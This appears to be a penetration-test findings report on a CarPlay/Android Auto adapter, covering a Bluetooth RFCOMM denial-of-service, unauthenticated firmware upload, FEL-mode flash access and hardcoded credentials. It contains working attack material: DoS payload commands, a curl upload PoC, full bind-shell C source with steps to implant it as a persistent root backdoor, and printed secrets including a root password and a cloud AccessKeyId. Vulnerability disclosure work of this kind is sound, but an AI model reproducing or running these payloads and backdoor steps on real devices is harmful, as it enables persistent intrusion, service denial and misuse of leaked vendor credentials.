## Confirmed Findings

### FINDING-001: HFP RFCOMM Persistent Denial of Service (Unauthenticated)

**Severity:** CRITICAL
**Component:** Bluetooth HFP (Hands-Free Profile) on RFCOMM Channel 7
**Device:** MAYTON_Pro2-3C48 (MAC: 14:85:54:03:1F:B7)
**Date:** 2026-01-11

**Summary:** Sustained fuzzing of the HFP RFCOMM channel causes the device's Bluetooth stack to enter an unrecoverable state where all RFCOMM connections are refused. Recovery requires power cycling the device.

---

#### Quick Reproduction (Reliable PoC)

**Prerequisites:**
```bash
# Linux with BlueZ (Kali recommended)
sudo apt install bluez python3
sudo hciconfig hci0 up
```

**One-liner attack:**
```bash
python3 payloads/bt-dos-poc.py 14:85:54:03:1F:B7
```

**Verify DoS state:**
```bash
python3 payloads/bt-dos-poc.py --verify
```

**Expected output:**
```
[ATTACK] Target: 14:85:54:03:1F:B7
[ATTACK] Channel: 7 (HFP)
[INFO] Establishing RFCOMM connection...
[ATTACK] Connected. Beginning payload injection...
[ATTACK] [01/30] Sending 4 bytes (text)
[ATTACK] [02/30] Sending 12 bytes (text)
...
[WARN] Connection dropped: [Errno 5] Input/output error
[WARN] Reconnect failed - DoS may be triggered!
[SUCCESS] Cannot reconnect. DoS state achieved.
[SUCCESS] DoS CONFIRMED: SDP works but RFCOMM refused
```

---

#### Manual Reproduction Steps

**Step 1: Identify target**
```bash
# Scan for device
hcitool scan
# Expected: 14:85:54:03:1F:B7  MAYTON_Pro2-3C48

# Verify SDP services
sdptool browse 14:85:54:03:1F:B7
# Expected: Shows RFCOMM channels 1, 2, 7
```

**Step 2: Connect to HFP channel (no pairing required)**
```bash
# Create ACL link
hcitool cc 14:85:54:03:1F:B7

# Connect RFCOMM channel 7
rfcomm connect hci0 14:85:54:03:1F:B7 7
# Expected: "Connected /dev/rfcomm0 to 14:85:54:03:1F:B7 on channel 7"
```

**Step 3: Send corruption payloads (in another terminal)**
```bash
# Null sleds (repeat 10+ times)
printf '\x00%.0s' {1..256} > /dev/rfcomm0

# Binary garbage
head -c 1024 /dev/urandom > /dev/rfcomm0

# Large buffer
yes A | head -c 4096 > /dev/rfcomm0

# Repeat until "Connection reset by peer" or I/O error
```

**Step 4: Verify DoS state**
```bash
# Release RFCOMM
rfcomm release hci0

# Try to reconnect - should fail
rfcomm connect hci0 14:85:54:03:1F:B7 7
# Expected: "Can't connect RFCOMM socket: Connection refused"

# SDP still works
sdptool browse 14:85:54:03:1F:B7
# Expected: Services still listed

# Device still visible
hcitool scan
# Expected: Device still appears
```

**Step 5: Recovery (requires physical access)**
```
Power cycle the device (unplug and replug USB)
```

---

#### Payloads that trigger DoS

| Payload | Size | Effect |
|---------|------|--------|
| `\x00` * 64 | 64B | Connection drop |
| `\x00` * 256 | 256B | State corruption |
| `bytes(0-255)` | 256B | Accelerates corruption |
| `A` * 4096 | 4KB | Connection drop |
| `\xff` * 256 | 256B | State corruption |
| `urandom(1024)` | 1KB | Cumulative damage |

**Critical pattern:** The cumulative effect of ~30 mixed payloads (nulls, binary, large buffers) corrupts internal state until RFCOMM service fails completely.

---

#### State During DoS

| Check | Command | Result |
|-------|---------|--------|
| USB enumeration | `lsusb \| grep 05ac:12a8` | **Present** |
| BT discovery | `hcitool scan` | **Working** |
| SDP browse | `sdptool browse MAC` | **Working** |
| L2CAP/ACL | `hcitool cc MAC` | **Working** |
| RFCOMM CH 1 | `rfcomm connect hci0 MAC 1` | **Refused** |
| RFCOMM CH 2 | `rfcomm connect hci0 MAC 2` | **Refused** |
| RFCOMM CH 7 | `rfcomm connect hci0 MAC 7` | **Refused** |
| New pairing | `bluetoothctl pair MAC` | **Failed** |

---

#### Root Cause Analysis

**Hypothesis:** Buffer or state corruption in the HFP/RFCOMM handler (`app/btapp`) that accumulates across malformed inputs until the service becomes unresponsive. The corruption does not trigger a full device reboot.

**Binary analysis (`btapp`):**
- BlueZ 5.63 fork with custom Lylink extensions
- No stack canary protection
- No ASLR (loads at fixed 0x10000)
- recv() at 0x85eac reads up to 65535 bytes

**Observed behavior:**
- Device kernel `dmesg` shows BT UART close/reopen during fuzzing
- `btapp` restarts (PID changes) but DoS persists
- No userspace segfault logged (state corruption, not crash)

---

#### Impact

- **Attack range:** Any attacker within Bluetooth range (~10m)
- **Authentication:** None required (FINDING-003)
- **Services affected:** CarPlay (CH 1), Android Auto (CH 2), HFP (CH 7)
- **Recovery:** Physical power cycle only
- **Attack duration:** ~30 seconds
- **Detectability:** Low (device appears available to users)

---

#### Evidence Files

| File | Description |
|------|-------------|
| `payloads/bt-dos-poc.py` | **Reliable PoC script** |
| `rfcomm-fuzz-v2.py` | General RFCOMM fuzzer |
| `rfcomm-hfp-fuzz.py` | HFP-targeted fuzzer with USB crash detection |
| `/home/nigel/autopro/rfcomm-fuzz-v2.log` | Fuzzer output logs |
| `/home/nigel/autopro/rfcomm-hfp-fuzz.log` | HFP fuzzer logs |

---

#### Recommendations

1. **Input validation:** Sanitize/limit RFCOMM payload sizes in `btapp`
2. **State machine hardening:** Reset HFP state machine on malformed input
3. **Watchdog recovery:** Auto-restart BT stack if RFCOMM fails to accept connections
4. **Rate limiting:** Limit rapid reconnection attempts from same MAC
5. **Fuzzing in QA:** Integrate RFCOMM fuzzing into release testing

---

### FINDING-002: HFP RFCOMM Temporary Connection Drops

**Severity:** Medium
**Component:** Bluetooth HFP (Hands-Free Profile) on RFCOMM Channel 7
**Device:** MAYTON_Pro2-3C48 (MAC: 14:85:54:03:1F:B7)
**Date:** 2026-01-11

**Summary:** Specific payloads cause individual I/O errors and connection drops on HFP channel, but device recovers after ~10 seconds.

**Triggering Payloads:**
- `\x00` * 64 (null sled)
- `bytes(range(256))` (byte range 0x00-0xFF)
- `A` * 4096+
- `A` * 16384
- Random 64-byte sequences after prior malformed data

**Behavior:** Connection drops with `[Errno 5] Input/output error`, reconnection succeeds after brief delay. CarPlay/AA channels (1, 2) unaffected during these transient failures.

**Notes:** These transient drops appear to be precursors to the persistent DoS (FINDING-001). Cumulative effect leads to full service failure.

---

### FINDING-003: Bluetooth Services Accept Unauthenticated Connections

**Severity:** High
**Component:** Bluetooth L2CAP/RFCOMM stack
**Device:** MAYTON_Pro2-3C48 (MAC: 14:85:54:03:1F:B7)
**Date:** 2026-01-11

**Summary:** The device accepts L2CAP and RFCOMM connections without requiring pairing or authentication. This enables unauthenticated access to all Bluetooth services.

**Accessible without pairing:**
| Layer | PSM/Channel | Service | Status |
|-------|-------------|---------|--------|
| L2CAP | PSM 3 | RFCOMM | **OPEN** |
| L2CAP | PSM 31 | ATT/GATT | **OPEN** |
| RFCOMM | CH 1 | Wireless iAP (CarPlay) | **OPEN** |
| RFCOMM | CH 2 | Android Auto | **OPEN** |
| RFCOMM | CH 7 | Hands-Free | **OPEN** |

**Impact:**
- Enables FINDING-001 (DoS) to be exploited without any authentication
- Any attacker in BT range can interact with CarPlay/AA/HFP services
- Potential for further attacks on protocol handlers (iAP, AA protocols)

**Verification:**
```bash
# Remove any existing pairing
bluetoothctl remove 14:85:54:03:1F:B7

# Connect to RFCOMM without pairing - succeeds
hcitool cc 14:85:54:03:1F:B7
rfcomm connect hci0 14:85:54:03:1F:B7 7
# Result: Connected /dev/rfcomm0 to 14:85:54:03:1F:B7 on channel 7
```

---

### FINDING-004: FEL Mode Provides Full Chip Control

**Severity:** CRITICAL
**Component:** USB / Allwinner V831 Boot ROM
**Device:** MAYTON_Pro2-3C48
**Date:** 2026-01-11

**Summary:** Device can enter Allwinner FEL (First Execution Level) boot ROM mode, providing complete low-level access to SPI flash, DRAM, and JTAG. This bypasses all software security controls.

**Trigger Method:**
Hold reset button while plugging in USB cable. Device enters FEL mode instead of normal boot.

**FEL Mode Details:**
```
USB ID: 1f3a:efe8 (Allwinner sunxi SoC OTG connector in FEL/flashing mode)
SoC: V831 (ID: 0x00181700)
SoC ID: 72800000:9c004804:01028400:404d168e
Scratchpad: 0x00027e00
```

**Capabilities via xfel tool:**
| Command | Effect |
|---------|--------|
| `xfel spinor read 0 16777216 dump.bin` | Dump entire 16MB SPI flash |
| `xfel spinor write 0 modified.bin` | **Write arbitrary firmware** |
| `xfel ddr` | Initialize DRAM controller |
| `xfel hexdump 0x40000000 256` | Read DRAM contents |
| `xfel jtag` | Enable JTAG debug interface |
| `xfel exec <addr>` | Execute code at address |
| `xfel reset` | Reset device |

**Impact:**
- **Full firmware extraction** - complete SPI flash dump obtained
- **Firmware modification** - can write arbitrary code to flash
- **JTAG enabled** - hardware debugging possible
- **Credential extraction** - all hardcoded secrets exposed
- **Persistent backdoor** - could modify firmware to enable permanent access

**Evidence:**
- Firmware dump: `/home/nigel/autopro/dump/spinor-full.bin` (16MB)
- Extracted filesystems: `/home/nigel/autopro/dump/fs1/`, `fs2/`, `fs3/`

---

### FINDING-005: Hardcoded Credentials in Firmware

**Severity:** HIGH
**Component:** Multiple (CGI, WiFi, System)
**Device:** MAYTON_Pro2-3C48
**Date:** 2026-01-11

**Summary:** Firmware contains multiple hardcoded credentials that are identical across all devices of this model. The root password is the **unchanged default TinaLinux password**, and the system uses a **weak password hashing algorithm** (DES crypt).

**Credentials Found:**

| Type | Location | Value |
|------|----------|-------|
| Root password | `/etc/shadow` | `tina` (hash: 91rMiZzGliXHM) |
| Default WiFi PSK | `/etc/wifi/hostapd.conf` | `88888888` |
| Default SSID | `/etc/wifi/hostapd.conf` | `smartLinkBox` |
| Aliyun AccessKeyId | `index.cgi` | `LTAI5tPPbTZ5JjXvbGWnHe6g` |
| Aliyun RoleArn | `index.cgi` | `acs:ram::1869969722566981:role/ramosstest` |

**Root Password Analysis:**
```
Hash: 91rMiZzGliXHM
Format: DES crypt (13 chars, salt: "91")
Password: tina
```

**Security Issues:**

1. **Default Password Not Changed:** The root password `tina` is the well-known default for TinaLinux (Allwinner's OpenWRT fork). Vendor shipped production devices without changing it.

2. **Weak Password Policy:**
   - Uses legacy DES crypt hashing (only 8 character max, trivially crackable)
   - No password complexity requirements
   - Same password across all devices

3. **WiFi Password Weakness:**
   - Only 8 numeric digits (`88888888`)
   - Easily guessable/brute-forceable
   - Same across all devices of this model

**Impact:**
- Any attacker with shell access can authenticate as root with `tina`
- WiFi password is trivially guessable (8 identical digits)
- Aliyun credentials may allow access to vendor cloud infrastructure
- All devices share same credentials = one compromise affects all units
- DES crypt can be brute-forced in seconds on modern hardware

---

### FINDING-006: Built-in ADB Daemon (Disabled by Default)

**Severity:** MEDIUM
**Component:** USB / Debug Interface
**Device:** MAYTON_Pro2-3C48
**Date:** 2026-01-11

**Summary:** Device contains a fully functional ADB daemon that can be enabled to provide root shell access over USB.

**ADB Components Found:**
```
/bin/adbd          - ADB daemon binary (103KB)
/bin/adb_shell     - Shell wrapper for ADB
/sbin/adb.sh       - Enable script: setusbconfig adb && adbd
```

**Enable Methods (Potential):**
1. CGI parameter `id=set&conn=adb` (needs WiFi access first)
2. Boot with `LY_BOOT_MODE=adb` (needs flash modification or env)
3. Modify firmware via FEL mode to auto-enable ADB

**Boot Mode Behavior:**
```bash
# From lyLink.sh
if [ $LY_BOOT_MODE == 'adb' ]; then
    export WORKDIR=/mnt/UDISK/app  # Uses UDISK for apps
elif [ $LY_BOOT_MODE == 'update' ]; then
    export WORKDIR=/mnt/backup/app  # Uses backup partition
else
    export WORKDIR=/mnt/customer/app  # Normal mode
fi
```

**Impact:**
- If enabled, provides full root shell over USB
- Combined with FEL mode, could create persistent ADB access
- No authentication on ADB shell (`adb_shell` just runs `/bin/sh`)

---

### FINDING-007: Unauthenticated Firmware Upload Without Signature Verification

**Severity:** CRITICAL
**Component:** CGI (index.cgi) + Update Daemon (/sbin/update) + SWUpdate
**Device:** MAYTON_Pro2-3C48
**Date:** 2026-01-11

**Summary:** The device accepts firmware updates via HTTP POST without any cryptographic signature verification. An attacker on the same network can upload arbitrary firmware and achieve persistent root code execution.

**Attack Chain:**

1. **CGI Upload (`id=upload`):**
   - POST multipart/form-data to `/cgi-bin/index.cgi?id=upload`
   - No authentication required
   - CORS allows cross-origin requests (`Access-Control-Allow-Origin: *`)
   - Writes to `/tmp/update.tmp` → renamed to `/tmp/update.img`

2. **Update Daemon (`/sbin/update`):**
   - Monitors `/tmp/update.img` for new files
   - Validation checks (BYPASSED):
     - Magic bytes: `0xAA55A55A` (must appear in file)
     - Project name: `ly2601` (strstr search for `ly_project_name`)
   - Copies to `/tmp/update.swu`
   - Runs: `swupdate_cmd.sh -i /tmp/update.swu -e stable,upgrade_recovery`

3. **SWUpdate Execution:**
   - swupdate binary supports `-k` (public key) and `-K` (AES key) flags
   - **NEITHER FLAG IS USED** - signature verification disabled
   - No signing keys (.pem/.key/.crt) found in firmware
   - Extracts CPIO archive and executes sw-description actions

**Verification (Static RE):**

```
# /sbin/update strings showing no signature check:
swupdate_cmd.sh -i %s -e stable,upgrade_recovery &

# swupdate invocation from swupdate_cmd.sh (no -k flag):
swupdate -v $check_version_para $swu_param -e $swu_software,$swu_mode

# Validation only checks magic and project name:
0xAA55A55A      - magic bytes
ly_project_name - must match U-Boot env (ly2601)
```

**Malicious SWU Requirements:**

| Field | Value | Purpose |
|-------|-------|---------|
| Format | CPIO archive | Standard SWU format |
| Magic | `0xAA55A55A` | Passes /sbin/update check |
| Project | Contains `ly_project_name` | Passes project check |
| sw-description | libconfig format | Defines update actions |
| Payload | Arbitrary files | Executed/installed by swupdate |

**Impact:**
- **Remote code execution** via WiFi network
- **Persistent compromise** - payload written to flash
- **No authentication** - any network client can upload
- **Cross-origin exploitable** - malicious website can trigger if user on device WiFi
- **Supply chain risk** - could be used to distribute malicious updates

**Proof of Concept Approach:**
```bash
# Create sw-description that runs arbitrary shell commands
# Package as CPIO with magic bytes and project name
# Upload via: curl -X POST -F "file=@malicious.swu" \
#   "http://192.168.1.101/cgi-bin/index.cgi?id=upload"
```

**Evidence:**
- CGI analysis: `NOTES/cgitestplan.md` (VULN-CGI-001)
- Update daemon strings: `/home/nigel/autopro/dump/fs1/sbin/update`
- swupdate config: No signature verification enabled

**Recommendations:**
- Enable swupdate signature verification with `-k` flag
- Generate signing keypair, embed public key in firmware
- Sign all legitimate updates with private key
- Rate limit firmware uploads
- Add authentication to CGI endpoints

---

### FINDING-008: Persistent Root Shell via FEL Firmware Modification

**Severity:** CRITICAL
**Component:** SPI Flash / Firmware / Boot Chain
**Device:** MAYTON_Pro2-3C48
**Date:** 2026-01-11

**Summary:** An attacker with physical access can use FEL mode to extract, modify, and reflash the device firmware, adding a persistent bind shell that provides root access over WiFi on every boot. The attack is fully reversible by reflashing the original firmware.

---

#### Prerequisites

**Hardware:**
- USB cable
- Physical access to device (to hold reset button)

**Software (on attack machine):**
```bash
# Install xfel (Allwinner FEL tool)
git clone https://github.com/xboot/xfel.git
cd xfel && make && sudo make install

# Install ARM cross-compiler
sudo apt install gcc-arm-linux-gnueabihf

# Install squashfs-tools
sudo apt install squashfs-tools
```

---

#### Attack Chain

**Phase 1: Firmware Extraction**

1. Enter FEL mode (hold reset button while plugging USB):
```
$ lsusb | grep Allwinner
Bus 001 Device 019: ID 1f3a:efe8 Allwinner Technology sunxi SoC OTG connector in FEL/flashing mode
```

2. Verify FEL connection and dump firmware:
```bash
$ sudo xfel version
AWUSBFEX ID=0x00181700(V831) dflag=0x44 dlength=0x08 scratchpad=0x00027e00

$ sudo xfel spinor read 0 16777216 spinor-full.bin
100% [================================================] 16.000 MB, 270.514 KB/s
```

3. Extract SquashFS rootfs (at offset 0x4A0000):
```bash
$ dd if=spinor-full.bin bs=1 skip=$((0x4A0000)) count=$((0x300000)) of=fs1.squashfs
$ unsquashfs -d fs1 fs1.squashfs
```

**Phase 2: Create Bind Shell Payload**

1. Compile static ARM bind shell:

```c
// bindshell.c - Bind shell on port 4444
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>

int main() {
    int srv = socket(AF_INET, SOCK_STREAM, 0);
    int opt = 1;
    setsockopt(srv, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));

    struct sockaddr_in addr = {
        .sin_family = AF_INET,
        .sin_port = htons(4444),
        .sin_addr.s_addr = INADDR_ANY
    };

    bind(srv, (struct sockaddr*)&addr, sizeof(addr));
    listen(srv, 1);

    while(1) {
        int client = accept(srv, NULL, NULL);
        if (fork() == 0) {
            dup2(client, 0);
            dup2(client, 1);
            dup2(client, 2);
            execl("/bin/sh", "sh", NULL);
            exit(0);
        }
        close(client);
    }
    return 0;
}
```

2. Cross-compile for ARM:
```bash
$ arm-linux-gnueabihf-gcc -static -o bindshell-arm bindshell.c
$ file bindshell-arm
bindshell-arm: ELF 32-bit LSB executable, ARM, EABI5 version 1 (GNU/Linux), statically linked
$ ls -la bindshell-arm
-rwxrwxr-x 1 user user 493604 Jan 11 07:13 bindshell-arm
```

**Phase 3: Modify Firmware**

1. Add bind shell to rootfs:
```bash
$ cp bindshell-arm fs1/bin/bindshell
$ chmod +x fs1/bin/bindshell
```

2. Add to init script (`fs1/etc/init.d/rc.final`):
```bash
$ cat >> fs1/etc/init.d/rc.final << 'EOF'

# Start bind shell on port 4444
/bin/bindshell &
EOF
```

3. Repack SquashFS with matching compression:
```bash
$ mksquashfs fs1 fs1-modified.squashfs -comp xz -b 262144 -noappend
Parallel mksquashfs: Using 12 processors
Creating 4.0 filesystem on fs1-modified.squashfs, block size 262144.
Filesystem size 2884.65 Kbytes (2.82 Mbytes)

$ ls -la fs1-modified.squashfs
-rw-r--r-- 1 user user 2957312 Jan 11 07:13 fs1-modified.squashfs
```

4. Create modified flash image:
```bash
$ cp spinor-full.bin spinor-modified.bin
$ dd if=fs1-modified.squashfs of=spinor-modified.bin bs=1 seek=$((0x4A0000)) conv=notrunc
2957312+0 records in
2957312+0 records out
```

**Phase 4: Flash Modified Firmware**

1. Re-enter FEL mode (hold reset while plugging USB)

2. Flash modified image:
```bash
$ sudo xfel spinor write 0 spinor-modified.bin
100% [================================================] 16.000 MB, 93.528 KB/s
```

3. Boot device normally (replug without holding reset)

---

#### Verification

**Connect to bind shell:**
```bash
$ nc 192.168.1.101 4444
id
uid=0(root) gid=0(root)

uname -a
Linux None 4.9.118 #631 PREEMPT Sat Jan 6 08:04:43 UTC 2024 armv7l GNU/Linux

cat /etc/shadow | head -3
root:91rMiZzGliXHM:1:0:99999:7:::
daemon:*:0:0:99999:7:::
ftp:*:0:0:99999:7:::
```

**System information from compromised device:**
```
processor       : 0
model name      : ARMv7 Processor rev 5 (v7l)
BogoMIPS        : 48.00
CPU implementer : 0x41
CPU architecture: 7
CPU part        : 0xc07

wlan0     Link encap:Ethernet  HWaddr 14:85:54:03:1F:B6
          inet addr:192.168.1.101  Bcast:192.168.1.255  Mask:255.255.255.0

/dev/root on / type squashfs (ro,relatime)
/dev/by-name/customer on /mnt/customer type squashfs (ro,relatime)
/dev/by-name/UDISK on /mnt/UDISK type jffs2 (rw,relatime)
```

---

#### Recovery

Restore original firmware at any time via FEL mode:
```bash
# Enter FEL mode (hold reset while plugging USB)
$ sudo xfel spinor write 0 spinor-full.bin
$ sudo xfel reset
```

---

#### Flash Layout Reference

| Offset | Size | Content |
|--------|------|---------|
| 0x000000 | ~300KB | boot0 + U-Boot |
| 0x4A0000 | 3MB | rootfs (SquashFS, XZ) **← Modified** |
| 0x7A0000 | ~4.5MB | /mnt/customer apps (SquashFS) |
| 0xC20000 | ~3.5MB | /mnt/backup (SquashFS) |

---

#### Files on Attack Machine

| Path | Description |
|------|-------------|
| `/home/nigel/autopro/dump/spinor-full.bin` | Original firmware backup (16MB) |
| `/home/nigel/autopro/dump/spinor-modified.bin` | Modified firmware with backdoor |
| `/home/nigel/autopro/dump/fs1/` | Extracted rootfs |
| `/home/nigel/autopro/dump/fs1-modified.squashfs` | Repacked rootfs |
| `/home/nigel/autopro/payload/bindshell.c` | Bind shell source |
| `/tmp/bindshell-arm` | Compiled ARM binary |

---

#### Impact

- **Persistent root access** - survives reboots, only removable via reflash
- **WiFi-based access** - connect from any device on 192.168.1.0/24
- **No authentication** - direct root shell on port 4444
- **Undetectable to user** - no visible indication of compromise
- **Physical access required** - but only once to install backdoor
- **Fully reversible** - original firmware backup allows clean restore

---

#### Recommendations

1. **Disable FEL mode** - Remove or secure the reset-to-FEL trigger
2. **Secure boot** - Implement signed boot chain to detect modifications
3. **Encrypted firmware** - Prevent extraction and analysis
4. **Read-protect SPI flash** - Hardware protection against dumps
5. **Tamper detection** - Alert on unauthorized flash writes

---

### FINDING-009: Likely Vulnerable to AirBorne (CVE-2025-24132)

**Severity:** CRITICAL
**Component:** CarPlay/AirPlay Implementation (rcpservice, libcarplay.so)
**Device:** MAYTON_Pro2-3C48
**Date:** 2026-01-11
**Status:** Unconfirmed (requires PoC validation)

**Summary:** The device implements Apple AirPlay functionality and runs firmware dated January 2024, predating the March 2025 security patches for the "AirBorne" vulnerability family. CVE-2025-24132 specifically affects CarPlay devices and enables zero-click remote code execution via stack-based buffer overflow.

---

#### Evidence

**AirPlay Implementation Confirmed:**
```
$ strings /tmp/app/rcpservice | grep -i airplay
AirPlayGeneric1,1
```

**Firmware Version (Pre-Patch):**
```json
{"appver" : "24010615.2601.1"}  // January 6, 2024
```

**Patch Timeline:**
- Firmware date: January 6, 2024
- AirBorne patches released: March 31, 2025
- Gap: **14+ months unpatched**

**Patched Versions (from Apple):**
- AirPlay audio SDK 2.7.1
- AirPlay video SDK 3.6.0.126
- CarPlay Communication Plug-in R18.1

---

#### CVE-2025-24132 Details

| Property | Value |
|----------|-------|
| Type | Stack-based buffer overflow |
| Attack Vector | Network (WiFi/same network) |
| User Interaction | None (zero-click) |
| Scope | CarPlay/AirPlay SDK devices |
| CVSS | 6.5 (Medium) - but enables RCE |

**Attack Scenarios:**
1. **Driver Distraction** - Display images/play audio on CarPlay screen
2. **Eavesdropping** - Access microphone via CarPlay
3. **Location Tracking** - Access GPS data via CarPlay
4. **Wormable Spread** - Chain with other AirBorne CVEs for network propagation

---

#### Attack Surface

The device exposes CarPlay services on multiple ports:

| Port | Service | Exposure |
|------|---------|----------|
| 50721/tcp | rcpservice (iAP2) | WiFi clients |
| 38185-38302/tcp | CarPlay sessions | WiFi clients |

**Attack Path:**
```
Attacker Phone ──WiFi──> Device Hotspot ──> rcpservice:50721
                                              │
                                              └──> AirPlay buffer overflow
                                                      │
                                                      └──> RCE as root
```

---

#### Verification Steps

**To confirm vulnerability:**

1. Check AirPlay implementation:
```bash
strings /tmp/app/rcpservice | grep -i airplay
# Expected: AirPlayGeneric1,1 (confirms AirPlay code)
```

2. Check firmware version:
```bash
cat /mnt/customer/app/system.json
# Look for appver < March 2025
```

3. Test with AirBorne PoC (when available):
```bash
# Use Oligo Security's testing methodology
# or craft malformed AirPlay packets targeting buffer overflow
```

---

#### Impact

- **Zero-click RCE** - No user interaction required
- **Network-based** - Any device on hotspot can attack
- **Root access** - rcpservice runs as root (PID 596)
- **Vehicle safety** - Could distract driver via display/audio
- **Privacy breach** - Potential microphone/location access
- **Wormable** - Can spread to other vulnerable devices on network

---

#### Recommendations

1. **Update CarPlay SDK** - Apply CarPlay Communication Plug-in R18.1 or later
2. **Update AirPlay SDK** - Apply AirPlay audio SDK 2.7.1 / video SDK 3.6.0.126
3. **Network isolation** - Limit which devices can connect to hotspot
4. **Input validation** - Add bounds checking to AirPlay packet parsing
5. **Least privilege** - Don't run rcpservice as root

---

#### References

- [Oligo Security - AirBorne Disclosure](https://www.oligo.security/blog/airborne)
- [Apple Security Update - AirPlay SDK](https://support.apple.com/en-us/122403)
- CVE-2025-24132, CVE-2025-24252, CVE-2025-24206, CVE-2025-24271
